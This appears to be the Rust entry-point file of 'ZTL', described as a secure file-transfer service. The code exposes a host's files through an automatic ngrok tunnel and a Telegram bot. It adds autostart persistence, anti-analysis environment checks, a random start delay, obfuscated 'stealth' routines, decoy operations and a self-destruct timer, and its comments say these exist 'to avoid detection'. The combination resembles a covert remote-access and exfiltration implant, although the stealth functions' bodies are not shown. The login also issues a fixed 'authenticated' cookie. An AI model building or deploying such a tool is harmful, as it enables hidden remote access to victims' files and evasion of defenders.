//! ZTL (Zero Time Link) - Main Application Entry Point
//! 
//! This module serves as the main entry point for the ZTL application, a secure file transfer
//! service with built-in authentication, tunneling, and stealth capabilities.
//! 
//! # Features
//! 
//! * Web-based file server with authentication
//! * Automatic ngrok tunnel creation for public access
//! * Stealth operations for secure execution
//! * Self-destruct capability for secure termination
//! * Dynamic port allocation
//! * Telegram notifications for status updates
//! 
//! # Architecture
//! 
//! The application is built using the Actix-web framework and consists of several key components:
//! * Authentication system with login page
//! * File server for handling uploads and downloads
//! * Background services for tunneling and connectivity monitoring
//! * Stealth operations for secure execution
//! 
//! # Security
//! 
//! The application implements several security measures:
//! * Session-based authentication
//! * Encrypted file transfers
//! * Stealth operations to avoid detection
//! * Self-destruct capability
//! * Secure configuration handling

mod auth;
mod config;
mod connectivity;
mod encryption;
mod file_server;
mod ngrok;
mod notification;
mod stealth;
mod utils;
mod autostart;
mod telegram_bot;

use actix_web::{
    App, HttpServer, middleware,
    web::{self, Form},
    HttpResponse, cookie::Cookie,
};
use log::{info, error};
use rand::Rng;
use std::sync::Arc;
use tokio::sync::Mutex;
use tokio::time::{sleep, Duration};
use serde::Deserialize;
use askama::Template;
use crate::auth::{AuthState, LoginTemplate};
use crate::config::Config;
use crate::file_server::FileServer;
use crate::ngrok::setup_ngrok_tunnel;
use crate::stealth::{a1, b2, c3, d4, u21, v22, perform_dummy_operations};
use crate::utils::find_available_port;
use std::sync::atomic::{AtomicBool, Ordering};

// Global flag to signal shutdown
static SHUTDOWN_SIGNAL: AtomicBool = AtomicBool::new(false);

/// Structure representing the login form data
#[derive(Deserialize)]
struct LoginForm {
    username: String,
    password: String,
}

/// Handler for serving the login page
/// 
/// Returns an HTML response with the login template
async fn login_page() -> HttpResponse {
    let template = LoginTemplate { error: None };
    match template.render() {
        Ok(body) => HttpResponse::Ok()
            .content_type("text/html; charset=utf-8")
            .body(body),
        Err(_) => HttpResponse::InternalServerError().finish(),
    }
}

/// Handler for processing login form submissions
/// 
/// # Arguments
/// 
/// * `form` - The submitted login form data
/// * `auth_state` - The application's authentication state
/// 
/// # Returns
/// 
/// Returns a redirect to the main page on success or the login page with an error on failure
async fn login_handler(
    form: Form<LoginForm>,
    auth_state: web::Data<AuthState>,
) -> HttpResponse {
    if auth_state.validate_user(&form.username, &form.password).await {
        HttpResponse::Found()
            .cookie(
                Cookie::build("ztl_session", "authenticated")
                    .path("/")
                    .secure(true)
                    .http_only(true)
                    .finish(),
            )
            .append_header(("Location", "/"))
            .finish()
    } else {
        let template = LoginTemplate {
            error: Some("Invalid username or password".to_string()),
        };
        match template.render() {
            Ok(body) => HttpResponse::Ok()
                .content_type("text/html; charset=utf-8")
                .body(body),
            Err(_) => HttpResponse::InternalServerError().finish(),
        }
    }
}

/// Starts the self-destruct timer for automatic shutdown
/// 
/// # Arguments
/// 
/// * `duration` - The time until shutdown
async fn start_self_destruct_timer(duration: Duration) {
    info!("Self-destruct timer started for {} seconds", duration.as_secs());
    sleep(duration).await;
    info!("Self-destruct timer expired, initiating shutdown...");
    SHUTDOWN_SIGNAL.store(true, Ordering::SeqCst);
}

/// Main application entry point
/// 
/// Sets up and runs the HTTP server with all required services:
/// * Authentication
/// * File server
/// * Ngrok tunneling
/// * Connectivity monitoring
/// * Stealth operations
#[actix_web::main]
async fn main() -> std::io::Result<()> {
    // Initialize logger
    env_logger::init_from_env(env_logger::Env::new().default_filter_or("info"));
    // Handle CLI flags early
    {
        let args: Vec<String> = std::env::args().collect();
        if args.iter().any(|a| a == "--install-autostart") {
            match autostart::install_autostart() {
                Ok(msg) => {
                    info!("{}", msg);
                    println!("{}", msg);
                    // do not exit; continue to start the server
                }
                Err(e) => {
                    error!("Autostart install failed: {}", e);
                    eprintln!("Autostart install failed: {}", e);
                    // continue to start the server regardless
                }
            }
        } else if args.iter().any(|a| a == "--uninstall-autostart") {
            match autostart::uninstall_autostart() {
                Ok(msg) => {
                    info!("{}", msg);
                    println!("{}", msg);
                    std::process::exit(0);
                }
                Err(e) => {
                    error!("Autostart uninstall failed: {}", e);
                    eprintln!("Autostart uninstall failed: {}", e);
                    std::process::exit(1);
                }
            }
        }
    }
    
    // Initialize random seed
    let sleep_time = {
        let mut rng = rand::thread_rng();
        rng.gen_range(5000..10000)
    };
    sleep(Duration::from_millis(sleep_time)).await;

    // Stealth checks
    if a1() {
        error!("Env check failed, exiting...");
        std::process::exit(1);
    }
    
    // Start dummy operations in background
    std::thread::spawn(move || {
        tokio::runtime::Runtime::new()
            .unwrap()
            .block_on(async {
                perform_dummy_operations().await;
            });
    });
    
    // Execute stealth functions
    b2().await;
    u21().await;
    c3().await;
    d4().await;
    v22().await;
    
    // Create config and auth state
    let mut config = Config::new();
    let auth_state = web::Data::new(AuthState::new());
    
    // Find an available port dynamically, starting with the configured port
    let preferred_port = config.port;
    let actual_port = find_available_port(preferred_port, None)
        .expect("Failed to find an available port");
    config.port = actual_port;
    
    let config = Arc::new(config);
    let file_server = Arc::new(Mutex::new(FileServer::new()));
    
    // Setup server
    let server_address = format!("0.0.0.0:{}", actual_port);
    info!("Service on {}", server_address);
    
    let config_clone = config.clone();
    let file_server_clone = file_server.clone();
    let auth_state_clone = auth_state.clone();

    // Start self-destruct timer (1 hour)
    tokio::spawn(start_self_destruct_timer(Duration::from_secs(3600)));
    
    let server = HttpServer::new(move || {
        App::new()
            .app_data(web::Data::new(config_clone.clone()))
            .app_data(web::Data::new(file_server_clone.clone()))
            .app_data(auth_state_clone.clone())
            .wrap(middleware::Logger::default())
            .wrap(middleware::DefaultHeaders::new().add(("X-Frame-Options", "DENY")))
            .service(
                web::resource("/login")
                    .route(web::get().to(login_page))
                    .route(web::post().to(login_handler))
            )
            .service(file_server::index)
            .service(file_server::download_folder)
            .service(file_server::preview)
            .service(file_server::upload_files)
            .service(file_server::download_file)
    })
    .bind(&server_address)?
    .run();
    
    // Setup ngrok and connectivity monitor in the background
    let config_clone = config.clone();
    tokio::spawn(async move {
        let sleep_time = {
            let mut rng = rand::thread_rng();
            rng.gen_range(500..1500)
        };
        sleep(Duration::from_millis(sleep_time)).await;
        
        // Initial ngrok setup
        let public_url = setup_ngrok_tunnel(config_clone.port).await;
        if !public_url.is_empty() {
            info!("Accessible at {}", public_url);
            
            // Start connectivity monitoring
            let mut monitor = connectivity::ConnectivityMonitor::new(config_clone.port);
            monitor.start_monitoring().await;
        } else {
            error!("Initial tunnel setup failed");
        }
    });

    // Start Telegram bot in the background
    tokio::spawn(async {
        if let Err(e) = telegram_bot::run_bot().await {
            error!("Telegram bot error: {}", e);
        }
    });

    // Monitor for shutdown signal
    let server_handle = server.handle();
    tokio::spawn(async move {
        while !SHUTDOWN_SIGNAL.load(Ordering::SeqCst) {
            sleep(Duration::from_secs(1)).await;
        }
        info!("Shutdown signal received, stopping server...");
        server_handle.stop(true).await;
    });
    
    // Wait for server to complete
    server.await
}